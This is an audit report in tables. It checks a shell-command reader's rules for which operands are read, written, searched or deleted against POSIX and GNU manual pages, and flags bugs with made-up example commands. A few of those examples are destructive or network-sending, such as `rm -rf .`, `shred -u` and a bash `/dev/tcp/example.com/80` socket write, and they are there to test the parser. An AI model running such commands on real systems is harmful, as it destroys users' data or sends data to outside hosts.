| D1.12 | :482 PATTERN_FIRST yq | first operand is the expression | none cited | yq cmd/utils.go processArgs (program source; no man page) | yq takes args[0] as expression only when "!maybeFile(args[0])" | CONTRADICTED | yq checks the disk: if the first operand is an existing file it is a file (yq's own help example: `yq -P -oy sample.json`). Made-up: `yq conf.yaml` -> reader yields nothing; yq reads conf.yaml. Also yq `-i, --inplace` "update the file in place" (cmd/root.go) is not known: `yq -i .a=1 conf.yaml` -> reader yields reads only. |
| D1.13 | :483 SEARCH_PROGS (grep egrep fgrep zgrep rg ag ack) | these are search programs (operands split into reads/searched, see D2.13) | none cited | POSIX grep OPERANDS | "A pathname of a file to be searched for the patterns" | SUPPORTED | Set membership is fine; the reads-vs-searched rule built on it is not in any manual (D2.13). |
| D1.14 | :485 LIST_PROGS ls | operands are paths listed, not read | none cited | POSIX ls OPERANDS | "A pathname of a file to be written." (its name/info is written) | SUPPORTED | |
| D1.15 | :485 LIST_PROGS du | operands looked at | none cited | POSIX du OPERANDS | "The pathname of a file whose size is to be written." | SUPPORTED | |
| D1.16 | :485 LIST_PROGS tree | operands listed | TREE-MAN | tree.1 DESCRIPTION (quote in reading_sources.json) | "lists all the files and/or directories" | SUPPORTED | |
| D1.17 | :485 LIST_PROGS exa | operands listed | EXA-MAN | exa.1.md SYNOPSIS | "`exa [options] [files...]`" | SUPPORTED | |
| D1.18 | :485 LIST_PROGS eza | operands listed | EZA-MAN | eza.1.md SYNOPSIS | "`eza [options] [files...]`" | SUPPORTED | |
| D1.19 | :485 LIST_PROGS lsd | operands listed | LSD-MAN | lsd.md SYNOPSIS | "`lsd [FLAGS] [OPTIONS] [--] [FILE]...`" | SUPPORTED | |
| D1.20 | :492 READ_PROGS cat | every operand is a file read | none cited | POSIX cat OPERANDS | "A pathname of an input file." | SUPPORTED | `-` is standard input; dropped by `_Ctx.add` (correct). |
| D1.21 | :492 READ_PROGS tac | read | GNU-TAC | coreutils.texi tac invocation | "copies each file ... to standard output, reversing the records" | PARTLY | Content read is right. `tac -s SEPARATOR` takes a value (coreutils: "-s separator") and is not known: `tac -s sep a.txt` -> reads sep and a.txt. `tac` is also listed twice in the set (harmless). |
| D1.22 | :492 READ_PROGS head | read | none cited | POSIX head OPERANDS | "A pathname of an input file." | SUPPORTED | `-n 5`, `-c 10` handled. |
| D1.23 | :492 READ_PROGS tail | read | none cited | POSIX tail OPERANDS | "A pathname of an input file." | SUPPORTED | |
| D1.24 | :492 READ_PROGS less | read | none cited | less.nro SYNOPSIS and OPTIONS | "-p pattern or --pattern=pattern"; "+ ... taken to be an initial command" | PARTLY | Operands are files shown (DESCRIPTION: "display the contents of a file"). But value options are not known: `less -p foo notes.txt` -> reads foo; `less +F log.txt` -> reads `+F`; `less -o saved.log notes.txt` -> reads saved.log (less writes a log, and only for piped input); `less -T tags.db notes.txt` -> reads tags.db (a tags file is read, so that one is accidental). |
| D1.25 | :492 READ_PROGS more | read | none cited | POSIX more OPERANDS | "A pathname of an input file." | SUPPORTED | |
| D1.26 | :492 READ_PROGS wc | read | none cited | POSIX wc OPERANDS | "A pathname of an input file." | SUPPORTED | GNU `--files0-from=F` (names read from F) is not drawn; outside POSIX. |
| D1.27 | :492 READ_PROGS diff | read | none cited | POSIX diff OPERANDS | "A pathname of a file to be compared." | SUPPORTED | With two directories the operands are walked rather than read (`diff -r dirA dirB` -> reads dirA, dirB); minor. |
| D1.28 | :492 READ_PROGS cmp | read (only first two operands, D2.11) | none cited | POSIX cmp OPERANDS | "A pathname of the first file to be compared." | SUPPORTED | See D2.11 and D2.12 for the `-i` problem. |
| D1.29 | :492 READ_PROGS sort | read | none cited | POSIX sort OPERANDS | "A pathname of a file to be sorted, merged, or checked." | SUPPORTED | `-o` handled in FILE_WRITE_OPTS. |
| D1.30 | :492 READ_PROGS uniq | read (overridden by D2.33: 2nd operand written) | POSIX-UNIQ (at D2.33) | POSIX uniq SYNOPSIS | "uniq [-c|-d|-u] [-f fields] [-s char] [input_file [output_file]]" | SUPPORTED | |
| D1.31 | :492 READ_PROGS cut | read | none cited | POSIX cut OPERANDS | "A pathname of an input file." | SUPPORTED | |
| D1.32 | :492 READ_PROGS nl | read | none cited | POSIX nl OPERANDS | "A pathname of a text file to be line-numbered." | SUPPORTED | |
| D1.33 | :492 READ_PROGS od | read | none cited | POSIX od OPERANDS | "A pathname of a file to be read." | SUPPORTED | A trailing `+offset` operand is an offset; it is dropped as numeric (fine). |
| D1.34 | :492 READ_PROGS xxd | read (2nd operand written, D2.33) | XXD-MAN (at D2.33) | xxd.1 SYNOPSIS | "[infile [outfile]]" | SUPPORTED | |
| D1.35 | :493 READ_PROGS hexdump | read | HEXDUMP-MAN | hexdump.1.adoc DESCRIPTION | "displays the specified files, or standard input" | SUPPORTED | `-f format_file` drawn read (correct by accident of value handling). |
| D1.36 | :493 READ_PROGS strings | read | none cited | POSIX strings OPERANDS | "A pathname of a regular file to be used as input." | SUPPORTED | |
| D1.37 | :493 READ_PROGS file | read | none cited | POSIX file DESCRIPTION/OPTIONS | "perform a series of tests ... on each specified file in an attempt to classify" | PARTLY | file looks at status and then at content (position-sensitive tests), so read is fair, but the page does not say "read" in those words. `file -m magic.db a.bin`: the magic file is read but not drawn; `file -f names.txt` (macOS `man file`: "Read the names of the files to be examined from namefile") -> nothing drawn. |
| D1.38 | :493 READ_PROGS md5sum sha1sum sha256sum sha512sum b2sum | read | GNU-CHECKSUMS | coreutils.texi checksum usage (quote in sources json) | "computes the checksum for the standard input" when `-` | SUPPORTED | `-c sums.md5`: list read (drawn); the files named inside are read too but cannot be known. |
| D1.39 | :493 READ_PROGS md5 | read | none cited | macOS `man md5` SYNOPSIS | "md5 [-pqrtx] [-c string] [-s string] [file ...]" | PARTLY | Operands are files read. `-s string` and `-c string` take a value not known to the reader: `md5 -s hello` -> reads hello (md5: "Print a checksum of the given string"). |
| D1.40 | :493 READ_PROGS shasum | read | SHASUM-POD | shasum script Usage | "shasum [OPTION]... [FILE]..." | SUPPORTED | `-a 256` handled. |
| D1.41 | :493 READ_PROGS base64 | read | GNU-BASE64 | coreutils.texi base64 invocation | "transforms data read from a file, or standard input" | SUPPORTED | |
| D1.42 | :493 READ_PROGS column | read | none cited | util-linux column.1.adoc | "Input is taken from _file_, or otherwise from standard input." | SUPPORTED | |
| D1.43 | :493 READ_PROGS comm | read | none cited | POSIX comm OPERANDS | "A pathname of the first file to be compared." | SUPPORTED | |
| D1.44 | :493 READ_PROGS paste | read | GNU-PASTE | coreutils.texi paste invocation; POSIX paste (saved) | "lines consisting of sequentially corresponding lines of each given file" | SUPPORTED | |
| D1.45 | :493 READ_PROGS join | read | GNU-JOIN | coreutils.texi join invocation | "a line for each pair of input lines that have identical join fields" | SUPPORTED | |
| D1.46 | :493 READ_PROGS fold | read | none cited | POSIX fold OPERANDS | "A pathname of a text file to be folded." | SUPPORTED | |
| D1.47 | :493 READ_PROGS fmt | read | GNU-FMT | coreutils.texi fmt invocation | "reads from the specified file arguments" | SUPPORTED | |
| D1.48 | :493 READ_PROGS iconv | read | POSIX-ICONV | POSIX iconv OPERANDS (saved) | "file A pathname of an input file." | SUPPORTED | |
| D1.49 | :493 READ_PROGS zcat | read | GZIP-MAN | gzip.1 DESCRIPTION | "uncompresses either a list of files on the command line or its standard input" | SUPPORTED | |
| D1.50 | :494 READ_PROGS bat, batcat | read | BAT-MAN, BAT-README | bat.1.in OPTIONS | "'-l'/'--language' that take values can be specified as ... '-l value'" | PARTLY | Operands are files read (DESCRIPTION). Value options are not known: `bat -l py a.txt` -> reads py; `bat --theme TwoDark a.txt` -> reads TwoDark. |
| D1.51 | :494 READ_PROGS jq, gojq | non-first operands read | none cited here | jq.1.prebuilt SYNOPSIS | "jq [options...] filter [files...]" | SUPPORTED | `--args` / `--jsonargs` handled. |
| D1.52 | :494 READ_PROGS yq | non-first operands read | none cited | yq cmd/utils.go | see D1.12 | CONTRADICTED | Same as D1.12 (`yq conf.yaml` yields nothing; `yq -i` edits in place). |
| D1.53 | :494 READ_PROGS awk, gawk, mawk | non-first operands read | none cited here (POSIX-AWK at D2.10) | POSIX awk OPERANDS | "file A pathname of a file that contains the input to be read" (with name=value exception) | SUPPORTED | name=value handled (D2.10). gawk -i see D1.9. |
| D1.54 | :494 READ_PROGS sed, gsed | non-first operands read | none cited | POSIX sed OPERANDS | "A pathname of a file whose contents are read and edited." | SUPPORTED | |
| D1.55 | :495 READ_PROGS grep, egrep, fgrep, zgrep | operands read | none cited | POSIX grep OPERANDS | "A pathname of a file to be searched for the patterns." | PARTLY | In practice these never reach READ_PROGS: the SEARCH_PROGS branch returns first and splits them into reads/searched by file extension (D2.13). |
| D1.56 | :495 READ_PROGS colordiff | read | COLORDIFF-MAN | colordiff.xml Description | "a wrapper for diff and produces the same output as diff" | SUPPORTED | |
| D1.57 | :495 READ_PROGS sdiff | read; `-o` written | GNU-SDIFF | diffutils.texi Invoking sdiff | "merges from-file with to-file, with output to outfile" | SUPPORTED | |
| D1.58 | :495 READ_PROGS expand | read | GNU-EXPAND | coreutils.texi expand invocation | "writes the contents of each given file" | SUPPORTED | |
| D1.59 | :501 LOOK_PROGS stat | operands looked at, not read | GNU-STAT | coreutils.texi stat invocation | stat reports file status (quote in sources json is about `-f`) | SUPPORTED | |
| D1.60 | :501 LOOK_PROGS readlink | looked at | POSIX-READLINK | POSIX readlink OPERANDS | "A pathname of a symbolic link to be read." | SUPPORTED | The link itself is read, not the target's content. |
| D1.61 | :501 LOOK_PROGS realpath | looked at | POSIX-REALPATH | POSIX realpath OPERANDS | "A pathname to be canonicalized." | SUPPORTED | |

#### Part 2. Per-program readings in `_interpret` (lines ~1644-1652 and ~1922-2180)

| row id | code (file:line) | what the row says | source cited | manual + section opened | manual sentence (short) | verdict | note |
|---|---|---|---|---|---|---|---|
| D2.1 | :1647 | `>`, `>|`, `>>` (with or without fd number) write the target | none cited | POSIX 2.7.2, 2.7.3 (saved V3_chap02) | "[n]>|word" ... output redirection opens the file for output | SUPPORTED | |
| D2.2 | :1647 | `&>`, `&>>`, and `>&word` (word not digits) write the target | none cited | bash.1 "Redirecting Standard Output and Standard Error" | "There are two formats ... &>word and >&word" | SUPPORTED | On the bashlex path only; see D2.7 for the fallback path. |
| D2.3 | :1648 | `>&` with a digits target is fd duplication, not a file | none cited | POSIX 2.7.6 | "If word evaluates to one or more digits ... a copy of the file descriptor" | SUPPORTED | `>&-` (close) target `-` is dropped by `_Ctx.add` (correct). |
| D2.4 | :1651 | `<` reads the target | none cited | POSIX 2.7.1 Redirecting Input | (section title) input redirection opens the file for reading | SUPPORTED | |
| D2.5 | :1647 | `<>` is a write (only) | none cited | POSIX 2.7.7 | "opened for both reading and writing ... If the file does not exist, it shall be created" | CONTRADICTED | The row misses the read; worse, in practice bashlex rejects `<>`, the fallback tokenizer runs and (D2.7) the target becomes a plain operand. Made-up: `cat 3<> data.txt` -> reads data.txt, no write; `<` and `>` counted as not_pathish. |
| D2.6 | :1644-1652 | `<&` is never a file | none cited | POSIX 2.7.5 | "If word evaluates to one or more digits ... If word evaluates to '-' ... closed" | SUPPORTED | POSIX leaves other words unspecified; bash says the same digits-or-`-` rule. |
| D2.7 | :178, :286 (fallback tokenizer feeding :1644) | redirect operators are recognised in the fallback tokenizer | none cited | POSIX 2.7 (redirection is not an operand) | "[n]>word" opens a file for output | CONTRADICTED | Code bug, not a table choice: `_REDIR` starts with `^` and is called as `_REDIR.match(s, i)`; in Python `^` only matches at the true string start, so for i > 0 it never matches. Every redirection in a line that bashlex rejects becomes ordinary words. Made-up: `sort a.txt > out.txt <<< hi` -> reads a.txt and out.txt, writes nothing. Also `end_cmd` drops any operator ending in `&` (`>&`, `<&`) with its target, so `>&file` is lost there too. |
| D2.8 | :759 NULL_DEVICES; `_Ctx.add` :923 | `/dev/tcp/host/port`, `/dev/udp/...` (not in the list) are ordinary files | none cited | bash.1 REDIRECTION special files | "bash attempts to open the corresponding TCP socket" | CONTRADICTED | `echo hi > /dev/tcp/example.com/80` -> writes the path as a file; sends/fetches empty. |
| D2.9 | :759 NULL_DEVICES and `/dev/fd/` | /dev/null, /dev/tty, /dev/stdin, /dev/stdout, /dev/stderr and /dev/fd/N are not files | POSIX-XBD-10.1, BASH-REDIRECTION | XBD 10.1 (fetched); bash.1 REDIRECTION | "Data written to /dev/null shall be discarded"; "/dev/fd/fd ... duplicate file descriptor fd" | SUPPORTED | bash's table is for redirections; as program operands the OS files behave the same way. `/dev/zero`, `/dev/random` are drawn as reads (harmless). |
| D2.10 | :1733-1739 cd, pushd | first non-dash word is the new cwd; non-path word -> cwd unknown; no word -> cwd unchanged | none cited | POSIX cd DESCRIPTION (fetched) | "If no directory operand is given and the HOME ... the directory named in the HOME" | CONTRADICTED | `cd` with no operand goes to HOME and `cd -` goes to OLDPWD, but the reader keeps the old cwd. Made-up: `cd - && cat notes.txt` -> reads /w/notes.txt. Also `cd .. && cat a.txt` makes cwd unknown because `..` fails is_pathish (D3.3). bash `pushd` with no word swaps the stack: same issue (bash.1 not checked for pushd detail). |
| D2.11 | :1741-1745 unset | every NAME after unset is a variable that is now unset | none cited | POSIX 2.15 unset (saved V3_chap02) | "If -f is specified, name refers to a function" | CONTRADICTED | `unset -f build` -> reader records variable `build` as unset (`unset={'build'}`, `assigned['build']=None`); the shell removes only a function. |
| D2.12 | :1933-1947 perl | no -e/-E: first operand executed; -n/-p: later operands read; -n/-p with -i: written | PERLRUN | perlrun.pod -n, -p, -i, -I | "-i ... renaming the input file, opening the output file by the original name" | PARTLY | -n/-p/-e parts SUPPORTED. With -i the file is read and rewritten; only the write is drawn. -I is written joined in perlrun ("-Idirectory"); the space form is not in the page, and the reader takes it as the program: `perl -I lib script.pl` -> executed lib (also `-M strict` -> executed strict). |
| D2.13 | :1957-1959 jq -f | with -f / --from-file the filter operand is a file read | JQ-MAN | jq.1.prebuilt -f / --from-file | "changes the filter argument to be interpreted as a filename" | SUPPORTED | |
| D2.14 | :1960-1963 ack -f / -g | with -f or -g there is no PATTERN operand; operands are paths searched | ACK-MAN | ack POD -f, -g | "PATTERN must not be specified, or it will be taken as a path to search." | SUPPORTED | `ack -g foo` "is exactly the same as" `ack -f | ack foo`. |
| D2.15 | :1964-1968 ag -g | operands not drawn (page silent) | AG-MAN | ag.1.md OPTIONS | "`-g PATTERN`: Print filenames matching PATTERN." | SUPPORTED | Skipping is consistent with what the page says. |
| D2.16 | :1969-1971 awk name=value | an operand name=value is an assignment, not a file | POSIX-AWK | POSIX awk OPERANDS assignment | "followed by the '=' character, shall specify a variable assignment" | SUPPORTED | |
| D2.17 | :1972-1974 cmp | only the first two operands are files | GNU-CMP | diffutils.texi Invoking cmp; POSIX cmp | "cmp options... from-file [to-file [from-skip [to-skip]]]" | SUPPORTED | |
| D2.18 | :1980-1984 sed -i | sed -i / --in-place: operands written | none cited | GNU sed Command-Line Options (fetched) | "This option specifies that files are to be edited in-place." | PARTLY | Edit in place = read then rewrite; only the write is drawn. See D2.19 for a bug in the same condition. |
| D2.19 | :1980-1981 (condition) | (intended) only sed/gsed with -i | none cited | diffutils.texi cmp options | "-i skip / --ignore-initial=skip" | CONTRADICTED | Python reads `A and B or C` as `(A and B) or C`, so the second half (`any(o.startswith("-i") ... for optvals)`) fires for ANY program that reaches this line with an `-i` option taking a value. Made-up: `cmp -i 5 a.bin b.bin` -> writes a.bin and b.bin (cmp only reads them). |
| D2.20 | :1985-1990 SEARCH_PROGS rule | an operand whose last part has an extension is "reads", otherwise "searched" | none cited | POSIX grep OPERANDS; ripgrep template.rg.1; ag.1.md; ack POD | "A pathname of a file to be searched for the patterns." | NOT IN MANUAL | No page opened ties read-vs-walk to a file-name extension; it is our own guess at file vs directory. Made-up: `grep foo notes` -> searched (content of the file `notes` is read); `grep foo Makefile` -> searched (COMMON_EXTENSIONLESS is not used here); `grep -r foo app.d` -> reads (a directory). |
| D2.21 | :1986-1987 rg --files | with --files every operand is a path searched (no pattern) | none cited | ripgrep flags/defs.rs `files` | "Print each file that would be searched." | SUPPORTED | |
| D2.22 | :1991-1998 dd | `if=` read, `of=` written | POSIX-DD | POSIX dd OPERANDS | "if=file Specify the input pathname"; "of=file Specify the output pathname" | SUPPORTED | |
| D2.23 | :1999-2002 mkdir | operands written (created) | POSIX-MKDIR | POSIX mkdir SYNOPSIS | "mkdir [-p] [-m mode] dir..." | SUPPORTED | `-m 755` value handled. |
| D2.24 | :2003-2013 chmod, chown | first operand is mode/owner; the rest are files whose attributes change (drawn as write, attribute-only) | POSIX-CHMOD, POSIX-CHOWN | POSIX chmod/chown SYNOPSIS; coreutils.texi chmod/chown | "chmod [-R] mode file..."; GNU: "{mode | --reference=ref_file} file..." | PARTLY | POSIX forms SUPPORTED; "write" for a mode change is our own reading (kept apart as attribute-only, fine). GNU `--reference=RFILE` replaces the mode/owner operand, so the first file is dropped: `chmod --reference=ref.txt notes.txt` -> nothing; `chown --reference=ref.txt a.txt b.txt` -> writes b.txt only. |
| D2.25 | :2014-2019 test, [ | unary file primaries (-b -c -d -e -f -g -h -L -p -r -S -s -u -w -x) look at the next word | POSIX-TEST | POSIX test OPERANDS (fetched) | "-e pathname True if pathname resolves to an existing directory entry." | PARTLY | Listed primaries SUPPORTED (-t is a file descriptor and rightly left out). POSIX 2024 also has binary "pathname1 -nt pathname2", "-ot", "-ef"; not handled: `test notes.txt -nt other.txt` -> nothing. |
| D2.26 | :753, :2069-2077 FIND_EXEC | -exec, -execdir, -ok, -okdir: words up to `;`/`+` are a command run | POSIX-FIND, GNU-FIND | POSIX find -exec/-ok; man7 find(1) -execdir/-okdir | "-exec utility_name [argument ...] ;" | SUPPORTED | `{}` removed, so the files handed over are not named (correct). |
| D2.27 | :755, :2078-2080 FIND_FILE_ACTIONS | -fprint, -fprint0, -fls, -fprintf: next word is a file written | GNU-FIND | man7 find(1) ACTIONS | "-fprint file ... If file does not exist when find is run, it is created" | SUPPORTED | |
| D2.28 | :2081-2082 find -delete | files deleted are not named; skipped | GNU-FIND | man7 find(1) -delete | "Delete files or directories" | SUPPORTED | |
| D2.29 | :2084-2089 find start points | words before the first `-`, `(`, `!` are start points (searched) | none cited at this line (POSIX-FIND at :752) | POSIX find OPERANDS | "up to but not including the first operand that starts with a '-', or is a '!' or a '('" | PARTLY | Rule matches POSIX, but the most common start point `.` (and `..`) is dropped by is_pathish (D3.3): `find . -name x` -> nothing searched. GNU `-files0-from file` (start points read from a file) not handled. |
| D2.30 | :2085 find leading options | `-H`, `-L`, `-P` anywhere, and a first word made of H L P E X d s x, are options before start points | none cited | POSIX find SYNOPSIS; macOS `man find` SYNOPSIS; man7 find(1) | "find [-H | -L | -P] [-EXdsx] [-f path] path ..." (macOS) | PARTLY | Supported letters are right. Missing GNU `-D debugopts` and `-Olevel`: `find -D tree src -name x` -> nothing (stops at `-D`); `find -O3 src -name x` -> nothing. BSD letters after the first word (`find -L -E src`) stop the scan. BSD `-f path` not handled. |
| D2.31 | :2091-2101 fd | first operand is the pattern, later ones paths searched; with --search-path the paths come from that option | FD-MAN | fd.1 SYNOPSIS and --search-path | "fd [FLAGS/OPTIONS] --search-path PATH --search-path PATH2 [PATTERN]" | SUPPORTED | |
| D2.32 | :2102-2105 LIST_PROGS | operands searched (looked at) | see D1.14-D1.19 | as D1.14-D1.19 | as above | SUPPORTED | |
| D2.33 | :2106-2110 tee | operands written; `-` is a file named `-` | POSIX-TEE | POSIX tee OPERANDS (saved); coreutils.texi tee | "If a file operand is '-', it shall refer to a file named -" | SUPPORTED | coreutils: GNU tee "conforms to POSIX and treats '-' as a file name". |
| D2.34 | :2111-2115 install -d | every operand is a directory created | GNU-INSTALL | coreutils.texi install invocation | "install [option]... -d directory..." | SUPPORTED | |
| D2.35 | :2116-2131 cp/mv/install/ln -t | with -t DIR all operands are sources and DIR is written | none cited for -t | coreutils.texi cp/mv/install/ln synopses | "install [option]... -t directory source..." | SUPPORTED | |
| D2.36 | :2117, :2121 cp `-` | for cp, `-` is a file named `-` | POSIX-CP | POSIX cp OPERANDS (saved) | "If a source_file operand is '-', it shall refer to a file named -" | SUPPORTED | |
| D2.37 | :2118, :2128-2130 mv | source read and deleted; target written | POSIX-MV | POSIX mv DESCRIPTION | "perform actions equivalent to the rename() function" | SUPPORTED | Old name is gone either by rename or by copy-then-remove. |
| D2.38 | :2119, :2127 ln | link name written; source not read | POSIX-LN | POSIX ln DESCRIPTION; coreutils.texi ln | "shall create a new directory entry at the destination path" | PARTLY | Two-operand and -t forms SUPPORTED. GNU one-operand form "creates a link to that file in the current directory" is not drawn: `ln ../shared/conf.txt` -> nothing. |
| D2.39 | :2133-2138 shred | overwritten (write); with -u / --remove deleted | GNU-SHRED | coreutils.texi shred -u | "After shredding a file, deallocate it (if possible) and then remove it" | SUPPORTED | |
| D2.40 | :2139-2142 rm, unlink, rmdir | operands deleted | none cited | POSIX rm/unlink/rmdir SYNOPSIS; POSIX rmdir -p | "rm [-diRrv] file..."; rmdir "-p Remove all directories in a pathname" | PARTLY | rm/unlink SUPPORTED. `rmdir -p a/b/c` also removes a/b and a; only a/b/c is drawn. `rm -rf .` drops `.` (D3.3). |
| D2.41 | :2143-2146 touch | operands written | none cited | POSIX touch OPERANDS | "A pathname of a file whose times shall be modified." | SUPPORTED | `-r ref_file`, `-t`, `-d` values handled (ref file not drawn as looked at; minor). |
| D2.42 | :2143-2146 truncate | operands written; `-s` value skipped | none cited | coreutils.texi truncate | "-r rfile ... Base the size of each file on the size of rfile." | CONTRADICTED | `-s SIZE` handled. `-r RFILE` is only looked at, but the reader draws it as written: `truncate -r ref.txt log.txt` -> writes ref.txt and log.txt. |
| D2.43 | :2152-2162 tar old option style | first positional word made of letters is a clump of option letters; f, b, C take the following words in order | GNU-TAR | tar.texi Old Option Style; option summary | "if the first argument does not start with '-', it is assumed to specify option letters" | CONTRADICTED | (a) The reader uses the first POSITIONAL word, not the first argument, and only skips when -c/-x/-t/-r/-u (or their long names) are present; with `--diff`, `--delete`, `-A` a member name is decoded as letters. Made-up: `tar --diff -f a.tar src` -> writes a.tar (`src` read as letters s,r,c). (b) Letters that take an argument are not only f, b, C: tar.texi lists "-T file", "-X file", "-g snapshot-file", "-K name", "-V name", "-N", "-L num", "-H format", "-F command". Made-up: `tar cTf list.txt out.tar` -> writes list.txt, reads out.tar (tar reads list.txt and writes out.tar). |
| D2.44 | :2163-2177 tar operations | -c/-r/-u: archive written, members read; -x/-t: archive read; -x writes into -C | GNU-TAR | tar.texi option summary | "--concatenate -A Appends other tar archives to the end of the archive"; "--delete Deletes members from the archive" | PARTLY | -c/-r/-u/-x/-t SUPPORTED. `-A`/`--concatenate` and `--delete` change the archive but are drawn as reads: `tar --delete -f a.tar notes` -> reads a.tar; `tar -A -f a.tar b.tar` -> reads a.tar, b.tar not drawn. With -c, `-C dir` changes where members are read from but is ignored: `tar -cf out.tar -C src a.txt` -> reads /w/a.txt (tar reads src/a.txt). Members named with -x are not drawn as written. |
| D2.45 | :2166-2168 tar `-` | archive `-` is standard input/output, not a file | GNU-TAR | tar.texi (quote in sources json) | "If you use '-' as an archive-name, tar reads the archive from standard input" | SUPPORTED | |
| D2.46 | :2169-2174 uniq, xxd | first operand read, second written | POSIX-UNIQ, XXD-MAN | POSIX uniq OPERANDS; xxd.1 SYNOPSIS | "output_file A pathname of the output file."; "[infile [outfile]]" | SUPPORTED | |
| D2.47 | :1922-1925 source, . | first operand executed (as a file at that path) | none cited | POSIX 2.15 dot (saved); bash.1 `.`/source | "If file does not contain a <slash>, the shell shall use the search path specified by PATH" | CONTRADICTED | (a) A name without `/` is looked up in PATH first, so `. env.sh` may run a file elsewhere (reader always draws ./env.sh). (b) bash's `source [-p path] filename` is not known: `source -p lib env.sh` -> executed lib. |
| D2.48 | :1926-1931 program run by its path | a program word starting with ./ ../ / ~/ is drawn executed, except when it starts with /usr/ /bin/ /sbin/ /opt/homebrew/ /usr/local/bin/ | none cited | macOS hier(7) (saved) | "/usr/local/ executables, libraries, etc. not included by the basic operating system" | NOT IN MANUAL | No page says these prefixes are not "executed". hier(7) describes /bin, /sbin, /usr as OS utilities but says /usr/local holds programs NOT from the base system, and /opt/homebrew is not in hier at all. `/usr/` already covers `/usr/local/bin/` (redundant entry). Made-up: `/usr/local/bin/tool data.txt` -> nothing drawn. |

#### Part 3. `_Ctx.add` (lines ~913-936) and the shape tests (lines ~104-150)

Manual basis for what a file name can be: POSIX XBD 3.146 Filename: "The bytes composing the name shall not
contain the <NUL> or <slash> characters." XBD 3.264 only ADVISES against a leading `-`. POSIX 2.13 (pattern
matching) applies to unquoted pattern characters; a quoted `[`, `*`, `?` is a literal character.

| row id | code (file:line) | what the row says | source cited | manual + section opened | manual sentence (short) | verdict | note |
|---|---|---|---|---|---|---|---|
| D3.1 | :918-919 | a word with an expansion left (`$`, backquote) is skipped as dynamic | none cited | (shell expansion, POSIX 2.6) | not opened for this row | NOT IN MANUAL | Design choice (value unknown at read time), not a manual claim. Fine as policy. |
| D3.2 | :928-929 | any word holding `* ? [ ] { }` is skipped as a glob, quoted or not | none cited | POSIX XBD 3.146 Filename; POSIX 2.13 | "shall not contain the <NUL> or <slash> characters" | CONTRADICTED | A QUOTED word is not expanded, so these are literal file names. Made-up: `cat '[id].tsx'` -> skipped glob; `echo hi > 'a{1}.txt'` -> skipped glob (the write is lost); `cat "dir/[id]/page.tsx"` -> skipped glob. `{}` is a bash brace expansion, not POSIX; even unquoted, `a{1}.txt` has no comma or range so bash leaves it as is. |
| D3.3 | :105-117 is_pathish via :930 | a word is dropped if it starts with `-`, has `://`, holds any of space, tab, newline, \| & ; < > ( ) $ backquote " ' \\ * ? [ ] { } ! ^ #, a control character, or is only digits/. , : + - | none cited | POSIX XBD 3.146 Filename; XBD 3.264 note | "Applications should avoid using filenames that have the <hyphen-minus> character as the first character" | CONTRADICTED | Every one of these characters is legal in a file name. Real-looking made-up names dropped: `cat 'my notes.txt'` (space), `cat 'notes!.txt'`, `cat 'x(1).txt'`, `cat 'a#b.txt'`, `cat 'x^y.txt'`, `cat -- -notes.txt` (after `--` a leading dash is a file), `cat 2024` (a file named 2024). Most important: the numeric rule also matches `.` and `..`: `ls .`, `find . -name x`, `rm -rf .`, `cp /tmp/a.txt .` (write to `.` lost), `cd ..` (cwd becomes unknown). Quoting removes the shell meaning of all these characters, so the test is about the word's text after quote removal and has no manual basis. |
| D3.4 | :924-925 | `-` is skipped unless the program treats it as a file (tee, cp) | POSIX-TEE, POSIX-CP | POSIX cat/sort/cut OPERANDS | "If a file is '-', the cat utility shall read from the standard input" | SUPPORTED | Matches POSIX for cat-like programs, tee and cp. |
| D3.5 | :926-927 | URL words (http, https, ftp, ws, wss) are skipped | none cited | not opened | | NOT IN MANUAL | Reasonable for file readings; `cat http://example.com/x` is a local path that would not exist. Policy, not manual. |
| D3.6 | :926 NULL_DEVICES | device names skipped | see D2.9 | see D2.9 | | SUPPORTED | (Same as D2.9; /dev/tcp issue in D2.8.) |
| D3.7 | :127-131 COMMON_EXTENSIONLESS | a fixed list of extension-less names (Makefile, Dockerfile, LICENSE, README, Gemfile, go.mod, ...) count as files | none cited | not opened (each name comes from a different tool's docs) | | NOT IN MANUAL | No source is cited for the list. `go.mod` and `go.sum` already have an extension (redundant). Used only by looks_like_path; NOT used by the SEARCH_PROGS rule (D2.20). |
| D3.8 | :138-153 looks_like_path (v2) | absolute paths may hold spaces and brackets; other words need `/`, an extension, a leading dot, or a COMMON_EXTENSIONLESS name; `s/a/b/`-shaped words are not paths | none cited | POSIX XBD 3.146, 3.254 Pathname | "A string that is used to identify a file." | NOT IN MANUAL | A shape guess with no manual. It drops real names: `notes`, `src`, `node_modules`, `v2` (no dot or slash), relative `dir/[id]/page.tsx` (only absolute paths get the v2 allowance). It accepts non-files: `application/json`, `text/plain`, `and/or`, `yes/no`, `1/2`, `origin/main`, `refs/heads/main`, `os.path`, `np.array`, `e.g.`-like `a.b.c`, `v1.2`. It also disagrees with is_pathish: `/x/My Docs/a.txt` passes looks_like_path but `_Ctx.add` drops it (is_pathish rejects the space). |
| D3.9 | :144 strict=True (v1) | used to decide if a bun/runner word is a script | none cited | not opened | | NOT IN MANUAL | Same shape test as D3.8 without the absolute-path allowance. |

#### Count

Rows by verdict (Parts 1-3, 118 rows counting each D-row once; D1.38 covers five checksum names in one row):

- SUPPORTED: 82
- PARTLY: 16
- NOT IN MANUAL: 7
- CONTRADICTED: 13

Rows with no [src] cited: most READ_PROGS entries (cat, head, tail, less, more, wc, diff, cmp, sort, cut, nl, od,
strings, file, md5, column, comm, fold, jq, yq, awk, sed, grep family), all redirection rows, cd/pushd, unset,
SEARCH_PROGS rule, rg --files, test's missing binary primaries, find start points/leading options, -t forms,
rm/unlink/rmdir, touch, truncate, source/., the run-by-path prefix list, and every row of Part 3.

##### CONTRADICTED rows (made-up example -> what the reader yields)

1. D1.12 / D1.52 yq: `yq conf.yaml` -> nothing (yq reads conf.yaml when the first operand is an existing file); `yq -i .a=1 conf.yaml` -> reads only (yq edits in place).
2. D2.5 `<>`: `cat 3<> data.txt` -> reads data.txt, no write (POSIX: opened for reading and writing, created if missing).
3. D2.7 fallback tokenizer (anchored `^` in `_REDIR.match(s, i)`): `sort a.txt > out.txt <<< hi` -> reads a.txt and out.txt, writes nothing.
4. D2.8 `/dev/tcp`: `echo hi > /dev/tcp/example.com/80` -> writes that path as a file; no send/fetch.
5. D2.10 cd: `cd - && cat notes.txt` -> reads /w/notes.txt (shell is in OLDPWD); `cd` alone keeps /w (shell goes to HOME).
6. D2.11 unset -f: `unset -f build` -> variable `build` recorded as unset (shell removes a function).
